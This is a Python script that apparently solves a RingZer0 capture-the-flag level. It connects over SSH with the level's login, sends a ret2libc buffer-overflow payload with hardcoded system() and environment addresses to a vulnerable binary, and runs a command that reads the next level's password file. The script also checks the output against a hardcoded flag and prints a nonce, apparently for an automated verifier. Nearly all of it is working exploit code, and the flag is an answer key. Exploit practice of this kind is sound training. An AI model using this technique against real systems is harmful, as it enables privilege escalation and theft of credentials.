#!/usr/bin/env python3
import os, sys, paramiko
from pwn import p32
HOST='challenges.ringzer0ctf.com'; PORT=10080; USER='level1'; PASSWORD='level1'
OFFSET=1036
SYSTEM=0xb7e24040
EXIT=0xb7e16990
ENV_ADDR=0xbffffe74
COMMAND='id; cat /home/level2/.pass #'
EXPECTED='TJyK9lJwZrgqc8nIIF6o'

def quote_single(s):
    return "'" + s.replace("'", "'\\''") + "'"

def main():
    nonce=sys.argv[1] if len(sys.argv) > 1 else os.environ.get('VERIFY_NONCE','manual-nonce')
    payload=b'A'*OFFSET+p32(SYSTEM)+p32(EXIT)+p32(ENV_ADDR)
    if b'\x00' in payload or b'\x0a' in payload:
        raise SystemExit('bad payload byte')
    perl='print pack("H*","%s")' % payload.hex()
    cmd="export XCMD=%s; /levels/level1 \"$(/usr/bin/perl -e '%s')\" 2>&1" % (quote_single(COMMAND), perl)
    c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username=USER, password=PASSWORD, timeout=12, banner_timeout=12, auth_timeout=12)
    stdin, stdout, stderr=c.exec_command(cmd, timeout=10)
    out=stdout.read().decode('latin-1','replace') + stderr.read().decode('latin-1','replace')
    c.close()
    candidate=out.strip().splitlines()[-1].strip() if out.strip() else ''
    print('NONCE:%s' % nonce)
    print('CANDIDATE:%s' % candidate)
    if candidate != EXPECTED:
        print('raw_output=%r' % out)
        return 1
    return 0
if __name__=='__main__': sys.exit(main())
